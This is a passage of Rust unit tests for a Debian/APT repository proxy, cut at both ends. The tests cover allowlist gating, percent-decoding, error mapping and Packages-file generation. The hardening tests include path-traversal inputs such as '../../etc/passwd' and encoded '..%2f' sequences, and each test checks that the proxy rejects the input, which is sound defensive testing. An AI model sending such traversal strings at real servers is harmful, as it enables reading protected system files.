        // Denied distribution.
        let resp = debian_filter_decision(&filter, Some("trixie"), None, None).unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Denied component.
        let resp =
            debian_filter_decision(&filter, Some("bookworm"), Some("contrib"), None).unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Denied architecture.
        let resp = debian_filter_decision(&filter, Some("bookworm"), Some("main"), Some("arm64"))
            .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
    }

    // -----------------------------------------------------------------------
    // #2460 hardening — encoded traversal, catch-all arch, pool fail-closed
    // -----------------------------------------------------------------------

    #[test]
    fn test_decode_to_fixpoint_collapses_multi_encoding() {
        assert_eq!(decode_to_fixpoint("main").as_deref(), Some("main"));
        // Single-encoded dot-dot.
        assert_eq!(
            decode_to_fixpoint("main/%2e%2e/contrib").as_deref(),
            Some("main/../contrib")
        );
        // Double-encoded dot-dot.
        assert_eq!(
            decode_to_fixpoint("main/%252e%252e/contrib").as_deref(),
            Some("main/../contrib")
        );
        // Legit epoch colon survives (not a separator).
        assert_eq!(
            decode_to_fixpoint("gcc_4%3a10.2.1-1_amd64.deb").as_deref(),
            Some("gcc_4:10.2.1-1_amd64.deb")
        );
        // Encoded `.deb` extension.
        assert_eq!(
            decode_to_fixpoint("0ad_1_arm64%252edeb").as_deref(),
            Some("0ad_1_arm64.deb")
        );
    }

    const TEST_BASE: &str = "http://deb.debian.org/debian";

    #[test]
    fn test_normalized_relpath_matches_reqwest_fetch_path() {
        // The gate input must equal the exact path reqwest fetches. For every
        // tricky encoding, assert normalized_debian_relpath == the path reqwest
        // (url crate) resolves for the same joined URL — no gate/fetch drift.
        for raw in [
            "dists/bookworm/main/binary-amd64/Packages.gz",
            "dists/bookworm/main/%2e%2e/contrib/binary-amd64/Packages.gz",
            // Literal-tab dot segment (what axum yields for %2e%09%2e).
            "dists/bookworm/main/.\t./contrib/binary-amd64/Packages.gz",
        ] {
            let full = format!("{}/{}", TEST_BASE, raw);
            let fetched = reqwest::Url::parse(&full).unwrap();
            let base = reqwest::Url::parse(TEST_BASE).unwrap();
            let expected = fetched
                .path()
                .strip_prefix(base.path().trim_end_matches('/'))
                .unwrap()
                .trim_start_matches('/')
                .to_string();
            // A control byte is refused up front (belt); otherwise parity holds.
            if raw.bytes().any(|b| b <= 0x20 || b == 0x7f) {
                assert!(normalized_debian_relpath(TEST_BASE, raw, false).is_err());
            } else {
                assert_eq!(
                    normalized_debian_relpath(TEST_BASE, raw, false).unwrap(),
                    expected,
                    "gate input must equal reqwest fetch path for: {raw:?}"
                );
            }
        }
    }

    #[test]
    fn test_gate_dists_blocks_tab_and_encoded_traversal() {
        let filter = DebianRepositoryConfig {
            distribution_paths: vec!["bookworm".to_string()],
            components: vec!["main".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        // Allowed request passes.
        assert!(gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main/binary-amd64/Packages.gz"
        )
        .is_ok());
        // Tab-formed dot-segment (axum-decoded %2e%09%2e) -> reforms to contrib.
        let resp = gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main/.\t./contrib/binary-amd64/Packages.gz",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Distribution escape via tab dot-segments -> trixie.
        let resp = gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main/.\t./.\t./trixie/main/binary-amd64/Packages.gz",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Single-encoded %2e%2e -> contrib.
        let resp = gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main/%2e%2e/contrib/binary-amd64/Packages.gz",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
    }

    #[test]
    fn test_has_encoded_path_separator() {
        // Encoded forward slash / backslash, any case, any decode layer.
        assert!(has_encoded_path_separator("main%2f..%2fcontrib"));
        assert!(has_encoded_path_separator("main%2F..%2Fcontrib"));
        assert!(has_encoded_path_separator("a%5cb"));
        assert!(has_encoded_path_separator("a%5Cb"));
        // Double-encoded (axum decodes once -> %2f reaches the fixpoint scan).
        assert!(has_encoded_path_separator("main%252f..%252fcontrib"));
        // Legitimate Debian paths: real separators and an epoch colon are fine.
        assert!(!has_encoded_path_separator("main/binary-amd64/Packages.gz"));
        assert!(!has_encoded_path_separator("gcc_4%3a10.2.1-1_amd64.deb"));
        assert!(!has_encoded_path_separator("0ad_1_arm64%252edeb"));
        assert!(!has_encoded_path_separator("Release"));
    }

    #[test]
    fn test_gate_dists_rejects_encoded_separator_with_400() {
        // Default filter (allow_encoded_separators = false) rejects an encoded
        // separator in the dists path with a clear 400 (#2562).
        let filter = DebianRepositoryConfig::default();
        let resp = gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main%2f..%2fcontrib/binary-amd64/Packages.gz",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
        // An encoded separator smuggled through the distribution segment is also
        // caught (the whole relative path is scanned).
        let resp = gate_debian_dists(&filter, TEST_BASE, "book%2f..worm", "Release").unwrap_err();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
        // A legitimate path (real separators, epoch colon) still passes.
        assert!(gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main/binary-amd64/Packages.gz"
        )
        .is_ok());
    }

    #[test]
    fn test_gate_dists_encoded_separator_opt_out() {
        // With the per-repo opt-out on, the encoded separator is no longer
        // rejected by the #2562 guard (it then flows to the normal gate, which
        // for an empty allowlist permits it).
        let filter = DebianRepositoryConfig {
            allow_encoded_separators: true,
            ..Default::default()
        };
        assert!(gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main%2f..%2fcontrib/binary-amd64/Packages.gz",
        )
        .is_ok());
    }

    #[test]
    fn test_gate_pool_rejects_encoded_separator_with_400() {
        let filter = DebianRepositoryConfig::default();
        let resp = gate_debian_pool(
            &filter,
            TEST_BASE,
            "main",
            "0/0ad/..%2f..%2f..%2fetc%2fpasswd",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
        // Legitimate pool path with an epoch-colon filename still passes.
        assert!(gate_debian_pool(
            &filter,
            TEST_BASE,
            "main",
            "g/gcc/gcc_4%3a10.2.1-1_amd64.deb"
        )
        .is_ok());
    }

    #[test]
    fn test_normalized_relpath_rejects_control_bytes_and_escape() {
        // Raw control byte (tab/LF/CR/space) refused up front.
        for bad in ["main/\t/Packages", "main/\n/Packages", "main/ /Packages"] {
            assert!(
                normalized_debian_relpath(TEST_BASE, bad, false).is_err(),
                "should reject control/ws: {bad:?}"
            );
        }
        // Escape above the base path is refused.
        assert!(normalized_debian_relpath(TEST_BASE, "../../etc/passwd", false).is_err());
    }

    #[test]
    fn test_normalized_relpath_rejects_encoded_separators() {
        // Encoded `/` and `\` in the proxy path are refused as defense-in-depth
        // (#2562), while the equivalent legitimate path resolves normally.
        for bad in [
            "dists/bookworm/main%2f..%2fcontrib/binary-amd64/Packages.gz",
            "dists/bookworm/main%2F..%2Fcontrib/binary-amd64/Packages.gz",
            "pool/main/m/mypkg%5c..%5cevil_1_amd64.deb",
            "pool/main/m/mypkg%5C..%5Cevil_1_amd64.deb",
        ] {
            assert!(
                normalized_debian_relpath(TEST_BASE, bad, false).is_err(),
                "should reject encoded separator: {bad:?}"
            );
        }
        // Legitimate request with real separators still resolves.
        assert_eq!(
            normalized_debian_relpath(
                TEST_BASE,
                "dists/bookworm/main/binary-amd64/Packages.gz",
                false,
            )
            .unwrap(),
            "dists/bookworm/main/binary-amd64/Packages.gz"
        );
    }

    #[test]
    fn test_gate_dists_blocks_encoded_separator() {
        let filter = DebianRepositoryConfig {
            distribution_paths: vec!["bookworm".to_string()],
            components: vec!["main".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        // Allowed request passes.
        assert!(gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main/binary-amd64/Packages.gz"
        )
        .is_ok());
        // Encoded-slash traversal is refused at the choke point as a malformed
        // request (#2562), uniformly with a 400 regardless of allowlist
        // contents — the encoded-separator belt fires before the allowlist gate.
        let resp = gate_debian_dists(
            &filter,
            TEST_BASE,
            "bookworm",
            "main%2f..%2fcontrib/binary-amd64/Packages.gz",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    }

    #[test]
    fn test_gate_pool_fail_closed_on_unparseable_arch() {
        let filter = DebianRepositoryConfig {
            components: vec!["main".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        // Allowed amd64 .deb passes.
        assert!(
            gate_debian_pool(&filter, TEST_BASE, "main", "0/0ad/0ad_0.0.26-3_amd64.deb").is_ok()
        );
        // arm64 denied.
        let resp = gate_debian_pool(&filter, TEST_BASE, "main", "0/0ad/0ad_0.0.26-3_arm64.deb")
            .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Denied component.
        let resp =
            gate_debian_pool(&filter, TEST_BASE, "contrib", "1/1oom/1oom_1_amd64.deb").unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Unparseable arch (encoded extension) -> fail closed.
        let resp = gate_debian_pool(
            &filter,
            TEST_BASE,
            "main",
            "0/0ad/0ad_0.0.26-3_arm64%252edeb",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
    }

    #[test]
    fn test_gate_pool_security_archive_gates_the_component_under_updates() {
        // The Debian security archive's pool is `pool/updates/{component}/...`
        // while its indexes stay `dists/{suite}/{component}`: the route hands
        // the gate `updates` as the component, and the gate must judge the
        // segment after it. Before the fix every security .deb was a 404 (#6797).
        let filter = DebianRepositoryConfig {
            components: vec!["main".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        let deb = "main/a/apache2/libapache2-mod-md_2.4.71-1~deb12u1_amd64.deb";
        assert!(gate_debian_pool(&filter, TEST_BASE, "updates", deb).is_ok());
        // A component outside the allowlist is still denied under updates/.
        let resp = gate_debian_pool(
            &filter,
            TEST_BASE,
            "updates",
            "contrib/1/1oom/1oom_1_amd64.deb",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // The architecture gate still applies.
        let resp = gate_debian_pool(
            &filter,
            TEST_BASE,
            "updates",
            "main/a/apache2/libapache2-mod-md_2.4.71-1~deb12u1_arm64.deb",
        )
        .unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // `updates` with no file below the component is not a pool file.
        let resp = gate_debian_pool(&filter, TEST_BASE, "updates", "main").unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // An allowlist that also names `updates` (the only way around this
        // before #6797) still serves the file. It passes because `main` is in
        // the list; the extra `updates` entry is harmless, not what admits it.
        let with_updates = DebianRepositoryConfig {
            components: vec!["main".to_string(), "updates".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        assert!(gate_debian_pool(&with_updates, TEST_BASE, "updates", deb).is_ok());
        // Naming only `updates` no longer admits `pool/updates/main/...`: the
        // segment below `updates/` is the component that is judged. This is
        // also what a repository with a real component named `updates` gets.
        let only_updates = DebianRepositoryConfig {
            components: vec!["updates".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        let resp = gate_debian_pool(&only_updates, TEST_BASE, "updates", deb).unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
    }

    #[test]
    fn test_by_hash_arch_allowed_cross_reference() {
        use std::collections::HashMap;
        let filter = DebianRepositoryConfig {
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        let mut table: HashMap<String, (String, u64)> = HashMap::new();
        table.insert("main/Contents-amd64.gz".into(), ("aaa".into(), 1));
        table.insert("main/Contents-arm64.gz".into(), ("bbb".into(), 2));
        table.insert(
            "main/dep11/Components-arm64.yml.gz".into(),
            ("ccc".into(), 3),
        );
        table.insert("main/i18n/Translation-en".into(), ("ddd".into(), 4));
        // amd64 index hash -> allowed.
        assert!(by_hash_arch_allowed(&table, "aaa", &filter));
        // arm64 Contents hash -> denied.
        assert!(!by_hash_arch_allowed(&table, "bbb", &filter));
        // arm64 dep11 hash -> denied.
        assert!(!by_hash_arch_allowed(&table, "ccc", &filter));
        // arch-independent i18n hash -> allowed.
        assert!(by_hash_arch_allowed(&table, "ddd", &filter));
        // Unknown hash -> fail closed.
        assert!(!by_hash_arch_allowed(&table, "zzz", &filter));
    }

    #[test]
    fn test_catchall_arch_gates_arch_scoped_metadata() {
        // Contents / dep11 expose the architecture in the leaf name.
        assert_eq!(
            catchall_arch("main/Contents-arm64.gz").as_deref(),
            Some("arm64")
        );
        assert_eq!(catchall_arch("Contents-amd64.gz").as_deref(), Some("amd64"));
        assert_eq!(
            catchall_arch("main/dep11/Components-arm64.yml.gz").as_deref(),
            Some("arm64")
        );
        assert_eq!(
            catchall_arch("main/Contents-udeb-arm64.gz").as_deref(),
            Some("arm64")
        );
        // Architecture-independent / non-arch metadata is not gated.
        assert_eq!(catchall_arch("main/Contents-all.gz"), None);
        assert_eq!(catchall_arch("main/Contents-source.gz"), None);
        assert_eq!(catchall_arch("main/i18n/Translation-en.gz"), None);
        assert_eq!(catchall_arch("main/source/Sources.gz"), None);
        assert_eq!(catchall_arch("main/binary-all/Packages.gz"), None);
    }

    #[test]
    fn test_catchall_arch_denies_out_of_allowlist() {
        let filter = DebianRepositoryConfig {
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        // Contents-arm64 (F3a) must be denied.
        let arch = catchall_arch("main/Contents-arm64.gz");
        let resp = debian_filter_decision(&filter, None, None, arch.as_deref()).unwrap_err();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
        // Contents-amd64 stays allowed.
        let arch = catchall_arch("main/Contents-amd64.gz");
        assert!(debian_filter_decision(&filter, None, None, arch.as_deref()).is_ok());
    }

    #[test]
    fn test_pool_arch_parse_fail_closed_semantics() {
        // The pool handler denies when an arch allowlist is set but the arch
        // cannot be parsed. Model that decision here: a percent-encoded `.deb`
        // extension collapses to a parseable filename via decode_to_fixpoint,
        // and a genuinely unparseable name yields None (handler -> 404).
        let decoded = decode_to_fixpoint("0ad_0.0.26-3_arm64%252edeb").unwrap();
        let fname = decoded.rsplit('/').next().unwrap();
        assert_eq!(
            parse_deb_filename(fname).map(|d| d.arch).as_deref(),
            Some("arm64")
        );
        // Unparseable -> None (fail-closed at the call site).
        assert!(parse_deb_filename("not-a-package").is_none());
    }

    // -----------------------------------------------------------------------
    // proxy_err_status_and_message (#1147)
    // -----------------------------------------------------------------------

    #[test]
    fn test_proxy_err_status_not_found_maps_to_404() {
        let err = crate::error::AppError::NotFound("missing".to_string());
        let (status, msg) = proxy_err_status_and_message(&err);
        assert_eq!(status, StatusCode::NOT_FOUND);
        assert_eq!(msg, "missing");
    }

    #[test]
    fn test_proxy_err_status_policy_hold_keeps_409_and_403() {
        let err = crate::error::AppError::Conflict("held".to_string());
        assert_eq!(
            proxy_err_status_and_message(&err),
            (StatusCode::CONFLICT, "held".to_string())
        );
        let err = crate::error::AppError::Authorization("rejected".to_string());
        assert_eq!(
            proxy_err_status_and_message(&err),
            (StatusCode::FORBIDDEN, "rejected".to_string())
        );
    }

    #[test]
    fn test_proxy_err_status_storage_maps_to_502() {
        let err = crate::error::AppError::Storage("io error".to_string());
        let (status, msg) = proxy_err_status_and_message(&err);
        assert_eq!(status, StatusCode::BAD_GATEWAY);
        assert!(msg.starts_with("Upstream fetch failed"));
    }

    #[test]
    fn test_proxy_err_status_validation_maps_to_502() {
        let err = crate::error::AppError::Validation("invalid path".to_string());
        let (status, _msg) = proxy_err_status_and_message(&err);
        assert_eq!(status, StatusCode::BAD_GATEWAY);
    }

    #[test]
    fn test_proxy_err_status_internal_maps_to_502() {
        let err = crate::error::AppError::Internal("boom".to_string());
        let (status, _msg) = proxy_err_status_and_message(&err);
        assert_eq!(status, StatusCode::BAD_GATEWAY);
    }

    // -----------------------------------------------------------------------
    // map_proxy_err wrapper (#1147)
    //
    // The wrapper is a one-liner over `proxy_err_status_and_message` plus
    // `into_response()`, but its branches still count as changed lines.
    // Exercising it here keeps the public surface covered.
    // -----------------------------------------------------------------------

    #[test]
    fn test_map_proxy_err_not_found_produces_404_response() {
        let resp = map_proxy_err(crate::error::AppError::NotFound("missing".to_string()));
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
    }

    #[test]
    fn test_map_proxy_err_other_errors_produce_502_response() {
        let resp = map_proxy_err(crate::error::AppError::Storage("io".to_string()));
        assert_eq!(resp.status(), StatusCode::BAD_GATEWAY);

        let resp = map_proxy_err(crate::error::AppError::Validation("v".to_string()));
        assert_eq!(resp.status(), StatusCode::BAD_GATEWAY);

        let resp = map_proxy_err(crate::error::AppError::Internal("i".to_string()));
        assert_eq!(resp.status(), StatusCode::BAD_GATEWAY);
    }

    // -----------------------------------------------------------------------
    // build_dists_response (#1147)
    //
    // The pure response builder shared by the dists() / dists_detecting_change()
    // / try_virtual_dists() / try_virtual_dists_detecting_change() paths.
    // Verifies the Content-Type fallback and length header.
    // -----------------------------------------------------------------------

    #[test]
    fn test_build_dists_response_uses_upstream_content_type_when_present() {
        let body = Bytes::from_static(b"Origin: Debian\n");
        let resp = build_dists_response(
            body.clone(),
            Some("application/octet-stream".to_string()),
            "text/plain; charset=utf-8",
        );
        assert_eq!(resp.status(), StatusCode::OK);
        let headers = resp.headers();
        assert_eq!(
            headers
                .get(CONTENT_TYPE)
                .and_then(|v| v.to_str().ok())
                .unwrap_or(""),
            "application/octet-stream"
        );
        assert_eq!(
            headers
                .get(CONTENT_LENGTH)
                .and_then(|v| v.to_str().ok())
                .unwrap_or(""),
            body.len().to_string()
        );
    }

    #[test]
    fn test_build_dists_response_falls_back_to_default_content_type() {
        let body = Bytes::from_static(b"abc");
        let resp = build_dists_response(body, None, "text/plain; charset=utf-8");
        assert_eq!(
            resp.headers()
                .get(CONTENT_TYPE)
                .and_then(|v| v.to_str().ok()),
            Some("text/plain; charset=utf-8")
        );
    }

    #[test]
    fn test_build_dists_response_empty_body_reports_zero_length() {
        let resp = build_dists_response(Bytes::new(), None, "text/plain; charset=utf-8");
        assert_eq!(
            resp.headers()
                .get(CONTENT_LENGTH)
                .and_then(|v| v.to_str().ok()),
            Some("0")
        );
    }

    // -----------------------------------------------------------------------
    // remote_member_upstream (#1147)
    //
    // Pure predicate used by the virtual dispatchers to decide whether to
    // try a member. Covers each branch (non-Remote, Remote without URL,
    // Remote with URL).
    // -----------------------------------------------------------------------

    fn test_member(
        repo_type: RepositoryType,
        upstream: Option<&str>,
    ) -> crate::models::repository::Repository {
        use crate::models::repository::{ReplicationPriority, Repository, RepositoryFormat};
        Repository {
            versioning_enabled: false,
            id: uuid::Uuid::new_v4(),
            key: "m".to_string(),
            name: "m".to_string(),
            description: None,
            format: RepositoryFormat::Debian,
            repo_type,
            storage_backend: "filesystem".to_string(),
            storage_path: "/tmp/m".to_string(),
            upstream_url: upstream.map(|s| s.to_string()),
            visibility: crate::models::repository::RepositoryVisibility::Private,
            is_public: false,
            quota_bytes: None,
            promotion_only: false,
            replication_priority: ReplicationPriority::LocalOnly,
            curation_enabled: false,
            curation_source_repo_id: None,
            curation_target_repo_id: None,
            curation_default_action: "allow".to_string(),
            curation_sync_interval_secs: 0,
            curation_auto_fetch: false,
            age_gate_enabled: false,
            age_gate_min_age_days: 7,
            project_id: None,
            created_at: chrono::Utc::now(),
            updated_at: chrono::Utc::now(),
        }
    }

    #[test]
    fn test_remote_member_upstream_skips_local_member() {
        let m = test_member(RepositoryType::Local, Some("https://upstream.test"));
        assert!(
            remote_member_upstream(&m).is_none(),
            "Local members never get proxied for dists"
        );
    }

    #[test]
    fn test_remote_member_upstream_skips_staging_member() {
        let m = test_member(RepositoryType::Staging, Some("https://upstream.test"));
        assert!(remote_member_upstream(&m).is_none());
    }

    #[test]
    fn test_remote_member_upstream_skips_remote_without_url() {
        let m = test_member(RepositoryType::Remote, None);
        assert!(
            remote_member_upstream(&m).is_none(),
            "A Remote member with no upstream_url is a misconfiguration; \
             skip rather than panic."
        );
    }

    #[test]
    fn test_remote_member_upstream_returns_url_for_valid_remote() {
        let m = test_member(RepositoryType::Remote, Some("https://deb.debian.org"));
        assert_eq!(remote_member_upstream(&m), Some("https://deb.debian.org"));
    }

    // -----------------------------------------------------------------------
    // Router construction
    //
    // Regression guard for #832: axum's matchit router panics at startup
    // if wildcard and parameter children coexist under the same parent.
    // Building the router exercises those insertions.
    // -----------------------------------------------------------------------

    #[test]
    fn test_router_builds_without_panic() {
        let _router: Router<SharedState> = router();
    }

    // -----------------------------------------------------------------------
    // parse_packages_request
    // -----------------------------------------------------------------------

    #[test]
    fn test_parse_packages_request_plain() {
        let req = parse_packages_request("main/binary-amd64/Packages").unwrap();
        assert_eq!(req.component, "main");
        assert_eq!(req.binary_arch, "binary-amd64");
        assert!(matches!(req.ext, PackagesExt::Plain));
    }

    #[test]
    fn test_parse_packages_request_gz() {
        let req = parse_packages_request("main/binary-amd64/Packages.gz").unwrap();
        assert!(matches!(req.ext, PackagesExt::Gz));
    }

    #[test]
    fn test_parse_packages_request_xz() {
        let req = parse_packages_request("contrib/binary-arm64/Packages.xz").unwrap();
        assert_eq!(req.component, "contrib");
        assert_eq!(req.binary_arch, "binary-arm64");
        assert!(matches!(req.ext, PackagesExt::Xz));
    }

    #[test]
    fn test_parse_packages_request_rejects_i18n() {
        assert!(parse_packages_request("main/i18n/Translation-en.xz").is_none());
    }

    #[test]
    fn test_parse_packages_request_rejects_sources() {
        assert!(parse_packages_request("main/source/Sources.gz").is_none());
        assert!(parse_packages_request("main/binary-amd64/Contents-amd64.gz").is_none());
    }

    #[test]
    fn test_parse_packages_request_rejects_wrong_depth() {
        assert!(parse_packages_request("main/binary-amd64").is_none());
        assert!(parse_packages_request("main/binary-amd64/extra/Packages").is_none());
    }

    // -----------------------------------------------------------------------
    // parse_deb_filename
    // -----------------------------------------------------------------------

    #[test]
    fn test_parse_deb_filename_valid() {
        let info = parse_deb_filename("nginx_1.24.0_amd64.deb").unwrap();
        assert_eq!(info.name, "nginx");
        assert_eq!(info.version, "1.24.0");
        assert_eq!(info.arch, "amd64");
        assert_eq!(info.package_type, "deb");
    }

    #[test]
    fn test_parse_deb_filename_complex_version() {
        let info = parse_deb_filename("libssl_3.0.2-0ubuntu1.10_arm64.deb").unwrap();
        assert_eq!(info.name, "libssl");
        assert_eq!(info.version, "3.0.2-0ubuntu1.10");
        assert_eq!(info.arch, "arm64");
    }

    #[test]
    fn test_parse_deb_filename_arch_all() {
        let info = parse_deb_filename("python3-pip_23.0_all.deb").unwrap();
        assert_eq!(info.name, "python3-pip");
        assert_eq!(info.version, "23.0");
        assert_eq!(info.arch, "all");
    }

    #[test]
    fn test_parse_deb_filename_udeb() {
        let info = parse_deb_filename("base-installer_1.200_amd64.udeb").unwrap();
        assert_eq!(info.name, "base-installer");
        assert_eq!(info.version, "1.200");
        assert_eq!(info.arch, "amd64");
        assert_eq!(info.package_type, "udeb");
    }

    #[test]
    fn test_parse_deb_filename_ddeb() {
        let info = parse_deb_filename("systemd-dbgsym_256_amd64.ddeb").unwrap();
        assert_eq!(info.name, "systemd-dbgsym");
        assert_eq!(info.version, "256");
        assert_eq!(info.arch, "amd64");
        assert_eq!(info.package_type, "ddeb");
    }

    #[test]
    fn test_parse_deb_filename_no_deb_extension() {
        assert!(parse_deb_filename("nginx_1.0_amd64.rpm").is_none());
    }

    #[test]
    fn test_parse_deb_filename_too_few_parts() {
        assert!(parse_deb_filename("nginx_amd64.deb").is_none());
    }

    #[test]
    fn test_parse_deb_filename_no_underscores() {
        assert!(parse_deb_filename("nginx.deb").is_none());
    }

    #[test]
    fn test_parse_deb_filename_empty_string() {
        assert!(parse_deb_filename("").is_none());
    }

    #[test]
    fn test_parse_deb_filename_just_extension() {
        assert!(parse_deb_filename(".deb").is_none());
    }

    #[test]
    fn test_parse_deb_filename_version_with_underscores_in_arch() {
        let info = parse_deb_filename("pkg_1.0_i386.deb").unwrap();
        assert_eq!(info.name, "pkg");
        assert_eq!(info.version, "1.0");
        assert_eq!(info.arch, "i386");
    }

    // -----------------------------------------------------------------------
    // build_packages_text
    // -----------------------------------------------------------------------

    #[test]
    fn test_build_packages_text_single_entry() {
        let entries = vec![package_entry(
            "nginx",
            "1.24.0",
            "amd64",
            "pool/main/n/nginx/nginx_1.24.0_amd64.deb",
            1024,
            "abc123",
            "HTTP server",
        )];
        let text = build_packages_text(&entries);
        assert!(text.contains("Package: nginx\n"));
        assert!(text.contains("Version: 1.24.0\n"));
        assert!(text.contains("Architecture: amd64\n"));
        assert!(text.contains("Filename: pool/main/n/nginx/nginx_1.24.0_amd64.deb\n"));
        assert!(text.contains("Size: 1024\n"));
        assert!(text.contains("SHA256: abc123\n"));
        assert!(text.contains("Description: HTTP server\n"));
    }

    #[test]
    fn test_build_packages_text_multiple_entries() {
        let entries = vec![
            package_entry(
                "pkg1",
                "1.0",
                "amd64",
                "pool/main/p/pkg1/pkg1_1.0_amd64.deb",
                100,
                "hash1",
                "Package 1",
            ),
            package_entry(
                "pkg2",
                "2.0",
                "arm64",
                "pool/main/p/pkg2/pkg2_2.0_arm64.deb",
                200,
                "hash2",
                "Package 2",
            ),
        ];
        let text = build_packages_text(&entries);
        assert!(text.contains("Package: pkg1\n"));
        assert!(text.contains("Package: pkg2\n"));
        // Entries should be separated by a blank line
        assert!(text.contains("\n\n"));
    }

    #[test]
    fn test_build_packages_text_empty() {
        let entries: Vec<PackageEntry> = vec![];
        let text = build_packages_text(&entries);
        assert!(text.is_empty());
    }

    #[test]
    fn test_build_packages_text_preserves_debian_control_fields() {
        let mut extra = std::collections::HashMap::new();
        extra.insert("Multi-Arch".to_string(), "same".to_string());
        let entries = vec![PackageEntry {
            control: DebControl {
                package: "libdemo".to_string(),
                version: "1.2.3-1".to_string(),
                architecture: "amd64".to_string(),
                maintainer: Some("Maintainer <m@example.test>".to_string()),
                installed_size: Some(42),
                depends: Some(vec!["libc6 (>= 2.36)".to_string(), "zlib1g".to_string()]),
                section: Some("libs".to_string()),
                priority: Some("optional".to_string()),
                homepage: Some("https://example.test/libdemo".to_string()),
                source: Some("demo-src".to_string()),
                description: Some("short description\nlong line\n.\nsecond paragraph".to_string()),
                extra,
                ..DebControl::default()
            },
            filename: "pool/main/libd/libdemo/libdemo_1.2.3-1_amd64.deb".to_string(),
            size: 4096,
            sha256: "sha256".to_string(),
            sha1: Some("sha1".to_string()),
            md5: Some("md5".to_string()),
        }];

        let text = build_packages_text(&entries);
        assert!(text.contains("Maintainer: Maintainer <m@example.test>\n"));
        assert!(text.contains("Installed-Size: 42\n"));
        assert!(text.contains("Depends: libc6 (>= 2.36), zlib1g\n"));
        assert!(text.contains("Section: libs\n"));
        assert!(text.contains("Priority: optional\n"));
        assert!(text.contains("Homepage: https://example.test/libdemo\n"));
        assert!(text.contains("Source: demo-src\n"));
        assert!(text.contains("Multi-Arch: same\n"));
        assert!(
            text.contains("Description: short description\n long line\n .\n second paragraph\n")
        );
        assert!(text.contains("MD5sum: md5\n"));
        assert!(text.contains("SHA1: sha1\n"));
        assert!(text.contains("SHA256: sha256\n"));
    }

    #[test]
    fn test_package_matches_requested_arch() {
        assert!(package_matches_requested_arch("amd64", "amd64"));
        assert!(package_matches_requested_arch("all", "amd64"));
        assert!(package_matches_requested_arch("all", "all"));
        assert!(!package_matches_requested_arch("amd64", "all"));
        assert!(!package_matches_requested_arch("arm64", "amd64"));
    }

    #[test]
    fn test_component_from_pool_path() {
        assert_eq!(
            component_from_pool_path("pool/non-free/n/nvidia/pkg_1_amd64.deb"),
            Some("non-free")
        );
        assert_eq!(component_from_pool_path("not-pool/pkg.deb"), None);
    }

    #[test]
    fn test_gzip_compress_is_deterministic() {
        let first = gzip_compress(b"Package: demo\n").unwrap();
        let second = gzip_compress(b"Package: demo\n").unwrap();
        assert_eq!(first, second);
    }

    // -----------------------------------------------------------------------
    // Upstream path construction for APT remote proxy (#674)
    // -----------------------------------------------------------------------

    #[test]
    fn test_upstream_dists_paths_match_debian_mirror_layout() {
        // All five metadata endpoints build upstream paths via
        // try_proxy_dists_file(state, repo, key, dist, suffix, ct).
        // The path is always "dists/{dist}/{suffix}". Verify the
        // expected paths match the real Debian/Ubuntu mirror layout.
        let cases = vec![
            ("trixie", "Release", "dists/trixie/Release"),
            ("trixie-updates", "Release", "dists/trixie-updates/Release"),
            ("bookworm", "InRelease", "dists/bookworm/InRelease"),
            (
                "bookworm-security",
                "InRelease",
                "dists/bookworm-security/InRelease",
            ),
            ("trixie", "Release.gpg", "dists/trixie/Release.gpg"),
            (
                "trixie",
                "main/binary-amd64/Packages",
                "dists/trixie/main/binary-amd64/Packages",
            ),
            (
                "trixie",
                "non-free/binary-arm64/Packages",
                "dists/trixie/non-free/binary-arm64/Packages",
            ),
            (
                "trixie",
                "main/binary-amd64/Packages.gz",
                "dists/trixie/main/binary-amd64/Packages.gz",
            ),
            (
                "trixie",
                "main/binary-amd64/Packages.xz",
                "dists/trixie/main/binary-amd64/Packages.xz",
            ),
            (
                "bookworm",
                "main/i18n/Translation-en.xz",
                "dists/bookworm/main/i18n/Translation-en.xz",
            ),
            (
                "bookworm",
                "main/i18n/Translation-en.gz",
                "dists/bookworm/main/i18n/Translation-en.gz",
            ),
            (
                "trixie",
                "main/source/Sources.xz",
                "dists/trixie/main/source/Sources.xz",
            ),
        ];
